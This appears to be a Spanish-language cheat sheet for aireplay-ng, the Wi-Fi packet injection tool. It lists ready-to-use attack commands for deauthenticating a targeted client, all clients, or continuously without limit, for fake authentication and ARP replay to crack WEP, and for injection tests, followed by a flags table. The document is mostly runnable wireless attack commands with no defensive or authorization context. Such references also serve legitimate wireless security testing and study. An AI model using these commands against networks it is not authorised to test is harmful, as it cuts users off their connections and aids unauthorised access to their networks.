# aireplay-ng — Inyeccion de Paquetes

## Ataques
```bash
# Deauth (el mas usado)
aireplay-ng -0 5 -a [BSSID_AP] -c [MAC_CLIENTE] wlan0mon  # cliente especifico
aireplay-ng -0 10 -a [BSSID_AP] wlan0mon                   # broadcast
aireplay-ng -0 0 -a [BSSID_AP] wlan0mon                    # continuo

# Fake Authentication (para WEP)
aireplay-ng -1 0 -a [BSSID] -h [MAC_TUYA] wlan0mon

# ARP Request Replay (acelerador WEP)
aireplay-ng -3 -b [BSSID] -h [MAC_TUYA] wlan0mon

# Test de inyeccion
aireplay-ng --test wlan0mon
aireplay-ng --test -b [BSSID] wlan0mon
```

## Flags
```
-0 [N]     deauth N veces (0=infinito)
-1 [N]     fake auth, retry cada N seg
-3         ARP replay
--test     test de inyeccion
-a [BSSID] AP objetivo
-c [MAC]   cliente objetivo
-h [MAC]   MAC de origen (la tuya)
```
